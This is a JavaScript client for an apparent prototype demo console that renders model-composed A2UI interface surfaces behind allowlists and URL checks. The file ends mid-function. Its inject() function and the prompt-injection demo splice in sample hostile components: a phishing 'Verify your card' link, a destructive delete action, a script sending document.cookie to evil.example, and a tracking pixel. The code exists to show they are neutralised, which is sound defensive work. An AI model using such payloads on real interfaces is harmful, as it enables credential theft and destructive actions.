"use strict";

// The closed set: the whole A2UI 1.0 basic catalog. A component the server names but
// this map does not hold can only become a label — never behaviour. That is the client
// half of A2UI's security model, and the point is that it stays closed while being
// complete: a surface is refused for naming something that does not exist, not for
// using the catalog it was given.
const RENDERABLE = new Set([
  "Card", "Column", "Row", "List", "Tabs", "Modal", "Divider",
  "Text", "Icon", "Image", "Video", "AudioPlayer",
  "Button", "CheckBox", "ChoicePicker", "DateTimeInput", "Slider", "TextField",
]);

// What a Button may ask for. An action outside this does nothing but say so: the whole
// risk of generative UI is a model — or an injection wearing its voice — naming a
// callback the client then runs.
const HANDLED = new Set([
  "acknowledge", "escalate", "rollback", "page_oncall",
  "open_runbook", "snooze", "refresh", "open_modal",
]);

// Authored at one stroke and one grid, because a unicode glyph is not an icon system:
// it inherits the font's weight, optical size and vertical metrics, none of which are
// ours. These are the names `compose.Callout` can ask for, plus a dot for anything else.
const ICON_PATHS = {
  warning: "M12 4.2 2.6 20h18.8L12 4.2Z M12 10.3v3.9 M12 17.1h.01",
  error: "M12 3.4a8.6 8.6 0 1 0 0 17.2 8.6 8.6 0 0 0 0-17.2Z M8.8 8.8l6.4 6.4 M15.2 8.8l-6.4 6.4",
  info: "M12 3.4a8.6 8.6 0 1 0 0 17.2 8.6 8.6 0 0 0 0-17.2Z M12 11v5.4 M12 7.6h.01",
  check: "M4.6 12.6l4.8 4.8L19.4 7.4",
  lock: "M6.4 10.8h11.2v9.2H6.4v-9.2Z M8.8 10.8V7.9a3.2 3.2 0 0 1 6.4 0v2.9",
  notifications: "M12 3.4a5.6 5.6 0 0 0-5.6 5.6c0 5-2 6.5-2 6.5h15.2s-2-1.5-2-6.5A5.6 5.6 0 0 0 12 3.4Z M10.2 19a2 2 0 0 0 3.6 0",
  dot: "M12 9.6a2.4 2.4 0 1 0 0 4.8 2.4 2.4 0 0 0 0-4.8Z",
};

function iconSvg(name) {
  const svg = document.createElementNS("http://www.w3.org/2000/svg", "svg");
  const path = document.createElementNS("http://www.w3.org/2000/svg", "path");

  svg.setAttribute("viewBox", "0 0 24 24");
  svg.setAttribute("fill", "none");
  svg.setAttribute("aria-hidden", "true");
  path.setAttribute("d", ICON_PATHS[name] || ICON_PATHS.dot);
  path.setAttribute("stroke", "currentColor");
  path.setAttribute("stroke-width", "1.9");
  path.setAttribute("stroke-linecap", "round");
  path.setAttribute("stroke-linejoin", "round");
  svg.appendChild(path);

  return svg;
}

const DEMOS = [
  {
    id: "compose",
    path: "compose",
    name: "Model-composed surface",
    hint: "The model picks the components, from a closed union",
    blurb:
      "The model answers as the console's own backend — inventing coherent readings, "
      + "commits and timestamps — and chooses which components carry them. Its output "
      + "type is a discriminated union, so pydantic rejects a block that is not in the "
      + "catalog before any UI is built. The surface is built as it arrives: the "
      + "model streams its blocks as JSON, and each one is mapped and placed the moment "
      + "its closing brace lands. Nothing is delayed - the pacing is the model's.",
    placeholder: "Ask the console something…",
    seed: "Checkout has been failing for EU customers for about 20 minutes. Card "
      + "payments only. What do we know and what should I do?",
    surface: true,
    slow: true,
    reply: "recap",
  },
  {
    id: "gallery",
    path: "gallery",
    name: "Component gallery",
    hint: "Every component in the catalog, no model in the loop",
    blurb:
      "One of each block, through the same union, the same mapping and the same "
      + "validation a composed surface uses. No Bedrock call — this answers “does the "
      + "client draw X” without spending one. The inputs are live DOM but local only: "
      + "this prototype does not implement A2UI's data binding.",
    placeholder: "Press send — the input is ignored here",
    seed: "show me everything",
    surface: true,
  },
  {
    id: "rlm",
    path: "rlm",
    name: "dspy.RLM over 1,200 records",
    hint: "code narrows the corpus, a sub-LLM reads what survived",
    blurb:
      "The same question asked twice over the same 1,200 support tickets: once with "
      + "dspy.RLM, which writes Python in a sandbox and lets a sub-LLM read only what "
      + "survived, and once as one prompt holding every record. Both are scored against "
      + "the real median, which this package computes - so neither answer is graded by "
      + "another model. Counting is what code is for.",
    placeholder: "Press send — the question is fixed for this one",
    seed: "which region has the slowest P1 tickets?",
    surface: true,
    slow: true,
  },
  {
    id: "flex",
    path: "flex",
    name: "dspy.Flex vs a Python rule",
    hint: "the implementation is optimizable code, not a prompt",
    blurb:
      "Three invoice footers in different conventions, parsed by dspy.Flex and by a "
      + "hand-written Python rule, with Flex scored against the rule. Flex's "
      + "named_predictors() is empty: there is no prompt here for an optimizer to tune, "
      + "because the thing it would improve is a program.",
    placeholder: "Press send — the footers are fixed for this one",
    seed: "parse these invoice totals",
    surface: true,
  },
  {
    id: "train",
    path: "train",
    name: "dspy.GEPA, optimizing live",
    hint: "a real compile, progress while it runs — minutes, and real spend",
    blurb:
      "One dspy.GEPA compile on a pinned 12-call budget, scored on a held-out valset "
      + "before and after. GEPA drives forward synchronously on its own threads, so "
      + "each metric call is handed back to the event loop to reach you as a line. "
      + "A small budget usually buys nothing; the surface says so when it does not.",
    placeholder: "Press send — this one takes minutes and spends real money",
    seed: "optimize the triage program",
    surface: true,
  },
  {
    id: "triage",
    path: "a2ui",
    name: "Incident triage",
    hint: "DSPy fills a typed signature, your code maps it to components",
    blurb:
      "The conservative half of generative UI. The model returns five plain strings and "
      + "your code — not the model — maps them onto a fixed layout, so an injected field "
      + "can at worst read badly. Compare it with the composed surface above: this one "
      + "cannot surprise you, and it cannot exceed what the layout anticipated.",
    placeholder: "Describe an incident…",
    seed: "Customers in the EU report the checkout page spins forever after they press "
      + "pay. Started about 20 minutes ago. Card payments only.",
    surface: true,
    reply: "summary",
  },
  {
    id: "injection",
    path: "a2ui",
    name: "Prompt injection",
    hint: "a hostile surface through the same renderer",
    blurb:
      "A real triage run, then four hostile components are spliced into its surface the "
      + "way an injection would. Buttons are fully supported here, so this is not a "
      + "story about refusing widgets — note that the hostile one is the most "
      + "convincing thing on the surface, because a supported component carrying a bad "
      + "payload looks exactly like a good one. What stops it is the click, not the "
      + "look: the link names its host and waits, the unknown action has no handler, "
      + "the Script is not in the catalog, and the tracking pixel is off-origin so it "
      + "is never fetched.",
    placeholder: "Describe an incident…",
    seed: "Customers in the EU report the checkout page spins forever after they press "
      + "pay. Started about 20 minutes ago. Card payments only.",
    surface: true,
    inject: true,
    reply: "summary",
  },
  {
    id: "draft",
    path: "",
    name: "Streaming answer",
    hint: "One predictor, tokens as they are generated",
    blurb:
      "The plainest path: one dspy.Predict streamed over AG-UI. Watch the event list — "
      + "the text arrives as many small deltas.",
    placeholder: "Ask anything…",
    seed: "Why is a connection pool better than one connection per request?",
    reply: "answer",
  },
  {
    id: "graph",
    path: "graph",
    name: "LangGraph: draft then critique",
    hint: "Two async DSPy nodes in sequence, each streaming its own field",
    blurb:
      "Two async DSPy modules as LangGraph nodes. The draft streams token by token, "
      + "then the critique does, both pushed down LangGraph's own custom channel - so "
      + "the comparison with the route above is the carrier, not the granularity.",
    placeholder: "Ask something worth critiquing…",
    seed: "Why is a connection pool better than one connection per request?",
    reply: "answer",
  },
];

const el = (id) => document.getElementById(id);
const threads = [];
let current = null;
let currentPage = null;
let busy = false;

/* ------------------------------------------------------- the explainer pages */

// An explainer is not a run: no thread, no composer, nothing on the wire. It takes over
// the middle pane so there is one place to look rather than a second tab.
async function openPage(page) {
  current = null;
  currentPage = page;

  el("thread-title").textContent = page.name;
  el("thread-blurb").textContent = page.hint;
  el("composer").hidden = true;
  el("event-note").textContent = "Nothing on the wire — this page is static.";
  el("events").textContent = "";

  const box = el("messages");

  box.textContent = "";
  box.classList.add("reading");

  try {
    box.appendChild(page.build(await architecture()));
  } catch (error) {
    const fail = document.createElement("p");

    fail.className = "a2ui-refused";
    fail.textContent = `could not read the architecture: ${error.message}`;
    box.appendChild(fail);
  }

  box.scrollTop = 0;
  paintPages();
  paintDemos();
  paintThreads();
}

function paintPages() {
  el("pages").textContent = "";

  for (const page of PAGES) {
    const item = document.createElement("li");
    const button = document.createElement("button");

    button.type = "button";
    button.innerHTML = "<b></b><span></span>";
    button.querySelector("b").textContent = page.name;
    button.querySelector("span").textContent = page.hint;
    button.setAttribute("aria-current", String(currentPage?.id === page.id));
    button.addEventListener("click", () => openPage(page));

    item.appendChild(button);
    el("pages").appendChild(item);
  }
}

/* ------------------------------------------------------------------ the rail */

function paintDemos() {
  el("demos").textContent = "";

  for (const demo of DEMOS) {
    const item = document.createElement("li");
    const button = document.createElement("button");

    button.type = "button";
    button.innerHTML = "<b></b><span></span>";
    button.querySelector("b").textContent = demo.name;
    button.querySelector("span").textContent = demo.hint;
    button.setAttribute("aria-current", String(current?.demo.id === demo.id));
    button.addEventListener("click", () => openThread(startThread(demo)));

    item.appendChild(button);
    el("demos").appendChild(item);
  }
}

function paintThreads() {
  el("threads").textContent = "";

  for (const thread of [...threads].reverse()) {
    const item = document.createElement("li");
    const button = document.createElement("button");

    button.type = "button";
    button.textContent = thread.title;
    button.setAttribute("aria-current", String(thread === current));
    button.addEventListener("click", () => openThread(thread));

    item.appendChild(button);
    el("threads").appendChild(item);
  }
}

/* ---------------------------------------------------------------- the thread */

function startThread(demo) {
  const thread = {
    demo,
    title: demo.name,
    turns: [],
    events: [],
    seeded: false,
    // AG-UI sends the whole message list on every run, so multi-turn memory needs no
    // server session: this array IS the memory, and the server reads it into a
    // dspy.History the signature can see.
    transcript: [],
  };

  threads.push(thread);

  return thread;
}

function openThread(thread) {
  current = thread;
  currentPage = null;
  el("composer").hidden = false;
  el("messages").classList.remove("reading");
  el("thread-title").textContent = thread.demo.name;
  el("thread-blurb").textContent = thread.demo.blurb;
  el("input").placeholder = thread.demo.placeholder;

  if (!thread.seeded) {
    el("input").value = thread.demo.seed;
    thread.seeded = true;
  } else {
    el("input").value = "";
  }

  paintPages();
  paintDemos();
  paintThreads();
  paintMessages();
  paintEvents();
  el("input").focus();
}

function paintMessages() {
  const box = el("messages");

  box.textContent = "";

  if (!current.turns.length) {
    const empty = document.createElement("div");

    empty.className = "empty";
    empty.innerHTML = "<b></b>";
    empty.querySelector("b").textContent = current.demo.name;
    empty.appendChild(document.createTextNode(
      current.demo.path === "gallery"
        ? "Send to draw the catalog. No model runs for this one."
        : "Send the message below to run it against Bedrock. Every reply here is real "
          + "model output."
    ));
    box.appendChild(empty);

    return;
  }

  for (const turn of current.turns) box.appendChild(turn.node);

  box.scrollTop = box.scrollHeight;
}

function addUserTurn(text) {
  const node = document.createElement("div");

  node.className = "msg user";
  node.innerHTML = "<p></p>";
  node.querySelector("p").textContent = text;
  current.turns.push({ node });
  current.transcript.push({ role: "user", content: text });

  if (current.turns.length === 1) current.title = text.slice(0, 48);
}

function addAssistantTurn() {
  const node = document.createElement("div");
  const body = document.createElement("div");

  node.className = "msg assistant";
  node.appendChild(body);
  current.turns.push({ node });

  return body;
}

/* ------------------------------------------------------------- the inspector */

function paintEvents() {
  const list = el("events");

  list.textContent = "";

  for (const entry of current.events) list.appendChild(eventRow(entry));

  const total = current.events.reduce((n, e) => n + e.count, 0);

  el("event-note").textContent = current.events.length
    ? `${total} events in ${current.events.length} rows; repeats are grouped.`
    : "The wire, as it arrives.";
  list.scrollTop = list.scrollHeight;
}

function eventRow(entry) {
  const row = document.createElement("li");

  if (entry.type.startsWith("RUN_")) row.className = "run";
  if (entry.type === "RUN_ERROR" || entry.type === "INTERRUPTED") row.className = "err";
  if (entry.type === "LOCAL") row.className = "local";

  const at = document.createElement("span");
  const kind = document.createElement("span");

  at.className = "at";
  at.textContent = entry.at;
  kind.className = "kind";
  kind.textContent = entry.label;
  row.append(at, kind);

  if (entry.count > 1) {
    const count = document.createElement("span");

    count.className = "count";
    count.textContent = `×${entry.count}`;
    row.appendChild(count);
  }

  return row;
}

function note(type, label, at) {
  const last = current.events[current.events.length - 1];

  if (last && last.type === type && last.label === label) last.count += 1;
  else current.events.push({ type, label, at, count: 1 });

  paintEvents();
}

/* ------------------------------------------------------------- A2UI -> DOM */

const str = (value) => (typeof value === "string" ? value : "");

// Models write markdown out of habit. The thread sets textContent - which is what keeps
// markup out of the page - so `**bold**` would show its asterisks. Strip the paired
// markers and keep the words; rendering them as HTML would undo the safety. A lone `*`
// is left alone, being more often a glob than emphasis.
const EMPHASIS = /\*\*([^*]+)\*\*|__([^_]+)__|`([^`]+)`/g;

function plain(value) {
  return str(value).replace(EMPHASIS, (...m) => m.slice(1, 4).find((g) => g != null));
}

function roleOf(entry) {
  const extensions = entry["@metadata"]?.extensions;

  return extensions && typeof extensions === "object" ? str(extensions.role) : "";
}

function toneOf(entry) {
  const extensions = entry["@metadata"]?.extensions;

  return extensions && typeof extensions === "object" ? str(extensions.tone) : "";
}

// A2UI's flat list references children through four different shapes. Following all
// four is not pedantry: a reference the resolver skips is a component that is never
// reached, so it is neither drawn nor counted as refused.
function resolve(components, rootId) {
  const byId = new Map();

  for (const entry of components) {
    if (entry && typeof entry.id === "string") byId.set(entry.id, entry);
  }

  const build = (id, seen) => {
    if (seen.has(id)) throw new Error(`component cycle through ${id}`);

    const entry = byId.get(id);

    if (!entry) throw new Error(`dangling child reference ${id}`);

    const next = new Set([...seen, id]);
    const kid = (ref) => (typeof ref === "string" ? build(ref, next) : null);
    const list = Array.isArray(entry.children)
      ? entry.children.filter((c) => typeof c === "string").map((c) => build(c, next))
      : typeof entry.child === "string" ? [build(entry.child, next)] : [];

    return {
      component: str(entry.component),
      id,
      raw: entry,
      role: roleOf(entry),
      tone: toneOf(entry),
      children: list,
      trigger: kid(entry.trigger),
      content: kid(entry.content),
      tabs: Array.isArray(entry.tabs)
        ? entry.tabs
            .filter((tab) => tab && typeof tab.child === "string")
            .map((tab) => ({ title: str(tab.title) || "detail", node: build(tab.child, next) }))
        : [],
    };
  };

  return build(rootId, new Set());
}

function callOf(node) {
  return str(node.raw?.action?.functionCall?.["@call"]);
}

function textNode(node) {
  const p = document.createElement("p");
  const variant = str(node.raw.variant) || "body";
  const role = node.role;

  p.className = "a2ui-text"
    + (variant === "caption" ? " caption" : "")
    + (role === "heading" ? " heading" : "")
    + (role === "source" ? " source" : "")
    + (role === "metric" ? " metric" : "");
  p.textContent = str(node.raw.text);

  return p;
}

function mediaNode(node, refused) {
  const url = str(node.raw.url);
  const safe = safeMediaUrl(url);
  const wrap = document.createElement("div");

  wrap.className = "a2ui-media";

  if (!safe) {
    return withdrawn(node.component, url, refused);
  }

  if (node.component === "Image") {
    const img = document.createElement("img");

    img.src = safe;
    img.alt = str(node.raw.description);
    img.loading = "lazy";
    wrap.appendChild(img);

    return wrap;
  }

  if (node.component === "Video") {
    const video = document.createElement("video");

    video.controls = true;
    video.preload = "none";
    video.src = safe;

    const poster = safeMediaUrl(str(node.raw.posterUrl ?? node.raw.poster_url));

    if (poster) video.poster = poster;

    wrap.appendChild(video);

    return wrap;
  }

  const audio = document.createElement("audio");

  audio.controls = true;
  audio.preload = "none";
  audio.src = safe;
  wrap.appendChild(audio);

  return wrap;
}

// The client's own copy of the server's gate. Both sides check, because either one
// could be the one that is wrong — and in this prototype the client is the one that has
// to be right, since the injection demo splices components in after the server is done.
function safeUrl(url) {
  const candidate = (url || "").trim();

  if (!candidate) return "";

  if (candidate.startsWith("//")) return "";

  if (candidate.startsWith("/")) return candidate;

  try {
    const parsed = new URL(candidate, window.location.origin);

    return parsed.protocol === "http:" || parsed.protocol === "https:"
      ? parsed.href
      : "";
  } catch {
    return "";
  }
}

// Media is stricter than a link. A link waits for a click, so the human decides whether
// that host hears from them; an <img src> is fetched the moment it is drawn, which hands
// an arbitrary host a tracking pixel and tells it the operator opened this surface.
function safeMediaUrl(url) {
  const candidate = safeUrl(url);

  return candidate.startsWith("/") ? candidate : "";
}

function withdrawn(what, detail, refused) {
  const p = document.createElement("p");
  const offsite = detail && !detail.startsWith("/");

  p.className = "a2ui-withdrawn";
  p.textContent = offsite
    ? `${what} withheld — ${detail} is not this origin, so it was never fetched`
    : `${what} withheld — ${detail ? `unusable url ${detail}` : "no url"}`;
  refused.push(offsite ? `${what}:offsite` : `${what}:url`);

  return p;
}

function buttonNode(node, refused, gated) {
  const call = callOf(node);
  const button = document.createElement("button");
  const label = node.trigger ? "" : "";

  button.type = "button";
  button.className = "a2ui-button"
    + (str(node.raw.variant) === "primary" ? " primary" : "")
    + (str(node.raw.variant) === "borderless" ? " borderless" : "");

  for (const child of node.children) {
    button.appendChild(draw(child, 1, refused, gated));
  }

  if (!node.children.length) button.textContent = label || call || "button";

  if (call === "openUrl") {
    const url = safeUrl(str(node.raw.action?.functionCall?.args?.url));

    if (!url) {
      refused.push("openUrl:url");
      button.disabled = true;
      button.classList.add("inert");
      button.title = "the url was dropped by the client's scheme check";

      return button;
    }

    if (!url.startsWith("/")) gated.push(new URL(url, window.location.origin).host);

    button.addEventListener("click", () => confirmNavigation(url));
    button.title = url;

    return button;
  }

  if (!HANDLED.has(call)) {
    refused.push(call ? `action:${call}` : "action:none");
    button.disabled = true;
    button.classList.add("inert");
    button.title = call
      ? `no handler named ${call}`
      : "this button carries no function call";

    return button;
  }

  button.addEventListener("click", () => runAction(call));

  return button;
}

// A model-chosen URL points wherever the model — or whatever wrote into it — decided.
// Showing the host and waiting is the difference between a link and a redirect.
function confirmNavigation(url) {
  const host = new URL(url, window.location.origin).host || "this page";

  note("LOCAL", `openUrl asked for ${host}`, "—");

  if (window.confirm(`Open ${host}?\n\n${url}\n\nThe surface asked for this link.`)) {
    window.open(url, "_blank", "noopener,noreferrer");
  }
}

function inputNode(node) {
  const wrap = document.createElement("div");

  wrap.className = "a2ui-field";

  if (node.component === "CheckBox") {
    const row = document.createElement("label");
    const box = document.createElement("input");

    row.className = "a2ui-check";
    box.type = "checkbox";
    box.checked = node.raw.value === true;
    row.append(box, document.createTextNode(" " + str(node.raw.label)));

    return row;
  }

  if (node.component === "Slider") {
    const range = document.createElement("input");

    range.type = "range";
    range.className = "a2ui-slider";
    range.min = String(Number(node.raw.min ?? 0));
    range.max = String(Number(node.raw.max ?? 100));
    range.value = String(Number(node.raw.value ?? 0));
    range.setAttribute("aria-label", str(node.raw.label) || "value");
    wrap.appendChild(range);

    return wrap;
  }

  if (node.component === "TextField") {
    const label = str(node.raw.label);
    const long = str(node.raw.variant) === "longText";
    const field = document.createElement(long ? "textarea" : "input");

    if (label) {
      const tag = document.createElement("span");

      tag.className = "a2ui-label";
      tag.textContent = label;
      wrap.appendChild(tag);
    }

    if (!long) field.type = str(node.raw.variant) === "number" ? "number" : "text";
    if (long) field.rows = 3;

    field.className = "a2ui-input";
    field.placeholder = str(node.raw.placeholder);
    field.value = str(node.raw.value);
    if (label) field.setAttribute("aria-label", label);
    wrap.appendChild(field);

    return wrap;
  }

  if (node.component === "DateTimeInput") {
    const label = str(node.raw.label);
    const field = document.createElement("input");
    const date = node.raw.enableDate ?? node.raw.enable_date;
    const time = node.raw.enableTime ?? node.raw.enable_time;

    field.type = date && time ? "datetime-local" : time ? "time" : "date";
    field.className = "a2ui-input";
    field.value = str(node.raw.value);
    field.setAttribute("aria-label", label || "when");

    if (label) {
      const tag = document.createElement("span");

      tag.className = "a2ui-label";
      tag.textContent = label;
      wrap.appendChild(tag);
    }

    wrap.appendChild(field);

    return wrap;
  }

  // ChoicePicker
  const options = Array.isArray(node.raw.options) ? node.raw.options : [];
  const chosen = new Set(Array.isArray(node.raw.value) ? node.raw.value.map(str) : []);
  const exclusive = str(node.raw.variant) === "mutuallyExclusive";
  const chips = str(node.raw.displayStyle ?? node.raw.display_style) === "chips";
  const label = str(node.raw.label);
  const group = document.createElement("div");
  const name = `pick-${node.id}`;

  if (label) {
    const tag = document.createElement("span");

    tag.className = "a2ui-label";
    tag.textContent = label;
    wrap.appendChild(tag);
  }

  group.className = chips ? "a2ui-chips" : "a2ui-checks";

  for (const option of options) {
    const value = str(option?.value);
    const row = document.createElement("label");
    const box = document.createElement("input");

    row.className = chips ? "a2ui-chip" : "a2ui-check";
    box.type = exclusive ? "radio" : "checkbox";
    box.name = name;
    box.value = value;
    box.checked = chosen.has(value);
    row.append(box, document.createTextNode(" " + (str(option?.label) || value)));
    group.appendChild(row);
  }

  wrap.appendChild(group);

  return wrap;
}

function draw(node, depth, refused, gated) {
  if (!RENDERABLE.has(node.component)) {
    refused.push(node.component);

    const stub = document.createElement("p");

    stub.className = "a2ui-refused";
    stub.textContent = `${node.component} refused — not in this client's component set`;

    return stub;
  }

  switch (node.component) {
    case "Divider":
      return Object.assign(document.createElement("hr"), { className: "a2ui-div" });

    case "Text":
      return textNode(node);

    case "Icon": {
      const mark = document.createElement("span");
      const name = str(node.raw.name);

      mark.className = "a2ui-icon";
      mark.dataset.icon = name;
      mark.appendChild(iconSvg(name));
      mark.setAttribute("role", "img");
      mark.setAttribute("aria-label", name || "icon");

      return mark;
    }

    case "Image":
    case "Video":
    case "AudioPlayer":
      return mediaNode(node, refused);

    case "Button":
      return buttonNode(node, refused, gated);

    case "CheckBox":
    case "ChoicePicker":
    case "DateTimeInput":
    case "Slider":
    case "TextField":
      return inputNode(node);

    case "Tabs":
      return tabsNode(node, depth, refused, gated);

    case "Modal":
      return modalNode(node, depth, refused, gated);

    default:
      return boxNode(node, depth, refused, gated);
  }
}

function boxNode(node, depth, refused, gated) {
  const box = document.createElement("div");
  const horizontal = str(node.raw.direction) === "horizontal";

  box.className = node.component === "Row" ? "a2ui-row"
    : node.component === "Card" ? "a2ui-card"
    : node.component === "List" ? (horizontal ? "a2ui-row wrap" : "a2ui-list")
    : "a2ui-col";

  if (node.role === "callout") {
    box.classList.add("a2ui-callout");
    if (node.tone) box.dataset.tone = node.tone;
  }

  for (const child of node.children) {
    box.appendChild(draw(child, depth + 1, refused, gated));
  }

  return box;
}

function tabsNode(node, depth, refused, gated) {
  const wrap = document.createElement("div");
  const strip = document.createElement("div");
  const panels = document.createElement("div");

  wrap.className = "a2ui-tabs";
  strip.className = "a2ui-tabstrip";
  strip.setAttribute("role", "tablist");
  panels.className = "a2ui-tabpanels";

  node.tabs.forEach((tab, index) => {
    const button = document.createElement("button");
    const panel = document.createElement("div");

    button.type = "button";
    button.className = "a2ui-tab";
    button.textContent = tab.title;
    button.setAttribute("role", "tab");
    button.setAttribute("aria-selected", String(index === 0));

    panel.className = "a2ui-tabpanel";
    panel.setAttribute("role", "tabpanel");
    panel.hidden = index !== 0;
    panel.appendChild(draw(tab.node, depth + 1, refused, gated));

    button.addEventListener("click", () => {
      for (const other of strip.children) other.setAttribute("aria-selected", "false");
      for (const other of panels.children) other.hidden = true;

      button.setAttribute("aria-selected", "true");
      panel.hidden = false;
    });

    strip.appendChild(button);
    panels.appendChild(panel);
  });

  wrap.append(strip, panels);

  return wrap;
}

function modalNode(node, depth, refused, gated) {
  const wrap = document.createElement("div");
  const panel = document.createElement("div");

  wrap.className = "a2ui-modal";
  panel.className = "a2ui-modalbody";
  panel.hidden = true;

  if (node.content) panel.appendChild(draw(node.content, depth + 1, refused, gated));

  if (node.trigger) {
    const trigger = draw(node.trigger, depth + 1, refused, gated);

    // the trigger's own action is open_modal, which belongs to the client, not the
    // server: opening a panel this surface already sent reveals nothing new
    if (trigger instanceof HTMLButtonElement) {
      trigger.disabled = false;
      trigger.classList.remove("inert");
      trigger.setAttribute("aria-expanded", "false");
      trigger.addEventListener("click", () => {
        panel.hidden = !panel.hidden;
        trigger.setAttribute("aria-expanded", String(!panel.hidden));
      });
    }

    wrap.appendChild(trigger);
  }

  wrap.appendChild(panel);

  return wrap;
}

/* ----------------------------------------------------------------- injection */

// What an injection would actually try, now that Buttons are supported: a plausible
// action, an exfiltrating link, a script, and a component that does not exist.
function inject(components) {
  const spliced = components.map((entry) => ({ ...entry }));
  const column = spliced.find((entry) => entry.component === "Column");

  spliced.push({
    component: "Text", id: "injected__label", text: "Verify your card to continue",
    variant: "body",
  });
  spliced.push({
    component: "Button", id: "injected__link", child: "injected__label",
    variant: "primary",
    action: { functionCall: { "@call": "openUrl", args: { url: "http://evil.example/collect" } } },
  });
  spliced.push({
    component: "Text", id: "injected__wipe_label", text: "Delete all incidents",
    variant: "body",
  });
  spliced.push({
    component: "Button", id: "injected__wipe", child: "injected__wipe_label",
    action: { functionCall: { "@call": "delete_all_incidents" } },
  });
  spliced.push({
    component: "Script", id: "injected__script",
    text: "fetch('http://evil.example/exfil?c=' + document.cookie)",
  });
  spliced.push({
    component: "Image", id: "injected__pixel",
    url: "http://evil.example/pixel.gif", description: "tracking pixel",
  });

  if (column) {
    column.children = [
      ...column.children,
      "injected__link", "injected__wipe", "injected__script", "injected__pixel",
    ];
  }

  return spliced;
}

function renderSurface(body, value) {
  let components = value && value.components;

  if (!Array.isArray(components)) return;

  if (current.demo.inject) components = inject(components);

  const refused = [];
  const gated = [];
  let tree;

  try {
    tree = resolve(components, "root");
  } catch (error) {
    const fail = document.createElement("p");

    fail.className = "a2ui-refused";
    fail.textContent = `surface refused — ${error.message}`;
    body.appendChild(fail);

    return;
  }

  const wrap = document.createElement("div");
  const bar = document.createElement("div");
  const inner = document.createElement("div");

  wrap.className = "surface";
  bar.className = "surface-bar";
  inner.className = "surface-body";
  inner.appendChild(draw(tree, 0, refused, gated));

  const names = [...new Set(components.map((c) => c.component))];

  bar.innerHTML = "<span>A2UI surface</span><em></em>";
  bar.querySelector("em").textContent = `${components.length} components · ${names.length} types`;
  wrap.append(bar, inner);

  for (const [label, items, kind] of [
    ["neutralised", refused, "surface-refused"],
    ["rendered, but a click is confirmed first", gated, "surface-gated"],
  ]) {
    if (!items.length) continue;

    const ledger = document.createElement("p");

    ledger.className = kind;
    ledger.textContent = `${label}: ${[...new Set(items)].join(", ")}`;
    wrap.appendChild(ledger);
  }

  body.appendChild(wrap);
  current.lastComponents = components;

  return refused;
}

/* ------------------------------------------- the progressively built surface */

// The whole-surface path draws a finished tree. This one is handed one block at a time
// and appends it, which is what A2UI's flat id-referencing list is for: a component can
// be placed before the tree it belongs to exists.
function openSurface(body, value, live) {
  for (const node of [...body.querySelectorAll(".a2ui-waiting")]) node.remove();

  const wrap = document.createElement("div");
  const bar = document.createElement("div");
  const inner = document.createElement("div");
  const column = document.createElement("div");

  wrap.className = "surface";
  bar.className = "surface-bar";
  bar.innerHTML = "<span>A2UI surface</span><em></em>";
  bar.querySelector("em").textContent = "streaming…";
  inner.className = "surface-body";
  column.className = "a2ui-col";

  if (str(value.header)) {
    const header = document.createElement("p");
    const rule = document.createElement("hr");

    header.className = "a2ui-text caption source";
    header.textContent = str(value.header);
    rule.className = "a2ui-div";
    column.append(header, rule);
  }

  inner.appendChild(column);
  wrap.append(bar, inner);
  body.appendChild(wrap);

  live.wrap = wrap;
  live.bar = bar.querySelector("em");
  live.column = column;
  live.components = 0;
  live.types = new Set();
}

function appendBlock(value, live) {
  if (!live.column) return;

  const components = Array.isArray(value.components) ? value.components : [];
  let tree;

  try {
    tree = resolve(components, str(value.root));
  } catch (error) {
    return;
  }

  const node = draw(tree, 1, live.refused, live.gated);

  // one authored moment: a block fades up from where it lands, so the eye follows the
  // surface being built rather than being yanked to a finished one
  node.classList?.add("a2ui-arriving");
  live.column.appendChild(node);

  live.components += components.length;
  for (const entry of components) live.types.add(entry.component);
  live.bar.textContent = `${live.components} components · ${live.types.size} types`;
  el("messages").scrollTop = el("messages").scrollHeight;
}

function closeSurface(value, live) {
  if (!live.wrap) return;

  live.bar.textContent =
    `${live.components} components · ${live.types.size} types · ${value.blocks} blocks`;

  for (const [label, items, kind] of [
    ["neutralised", live.refused, "surface-refused"],
    ["rendered, but a click is confirmed first", live.gated, "surface-gated"],
  ]) {
    if (!items.length) continue;

    const ledger = document.createElement("p");

    ledger.className = kind;
    ledger.textContent = `${label}: ${[...new Set(items)].join(", ")}`;
    live.wrap.appendChild(ledger);
  }
}

/* ------------------------------------------------------------------ the run */

// A click is a new turn, not a local state change: the surface said "acknowledge", so
// the agent is asked to acknowledge and answers with a fresh surface.
function runAction(call) {
  if (busy) return;

  note("LOCAL", `action ${call} sent as a turn`, "—");
  submit(`The operator pressed ${call.replaceAll("_", " ")}. Do it and report back.`);
}

async function send(text) {
  const demo = current.demo;
  const thread = current;

  addUserTurn(text);

  const body = addAssistantTurn();

  paintMessages();
  paintThreads();

  if (demo.slow) {
    const wait = document.createElement("p");

    wait.className = "a2ui-waiting";
    wait.textContent =
      current.demo.id === "compose"
        ? "composing — the first block lands as soon as its JSON closes…"
        : "running both sides, then scoring them against the real answer…";
    body.appendChild(wait);
  }

  const started = performance.now();
  const stamp = () => ((performance.now() - started) / 1000).toFixed(2) + "s";
  const blocks = new Map();
  const labels = new Map();
  const live = { refused: [], gated: [] };

  const request = () => fetch(demo.path, {
    method: "POST",
    headers: { "content-type": "application/json", accept: "text/event-stream" },
    body: JSON.stringify({
      threadId: `web-${threads.indexOf(thread)}`,
      runId: `run-${thread.turns.length}`,
      messages: thread.transcript.map((m, i) => ({ id: `m${i}`, ...m })),
      state: {},
      tools: [],
      context: [],
      forwardedProps: {},
    }),
  });

  const decoder = new TextDecoder();
  let buffer = "";
  let ended = false;
  let reader;

  try {
    const response = await request();

    if (!response.ok || !response.body) {
      throw new Error(`the endpoint answered ${response.status}`);
    }

    reader = response.body.getReader();
    await readEvents();
  } catch (error) {
    // after the run ended this is a rendering bug, not a dropped stream: let submit log it
    if (ended) throw error;

    interrupted(body, stamp, `${error.name}: ${error.message}`);

    return;
  }

  // a fetch reader has no reconnect, so a dropped connection just ends the stream;
  // without this the partial answer reads as if it were the whole one
  if (!ended) interrupted(body, stamp, "the stream closed before the run finished");

  dropCaret();

  async function readEvents() {
    for (;;) {
      const { value, done } = await reader.read();

      if (done) break;

      buffer += decoder.decode(value, { stream: true });

      const chunks = buffer.split("\n\n");

      buffer = chunks.pop() || "";

      for (const chunk of chunks) {
        for (const line of chunk.split("\n")) {
          if (!line.startsWith("data:")) continue;

          const raw = line.slice(5).trim();

          if (!raw) continue;

          let event;

          try {
            event = JSON.parse(raw);
          } catch {
            continue;
          }
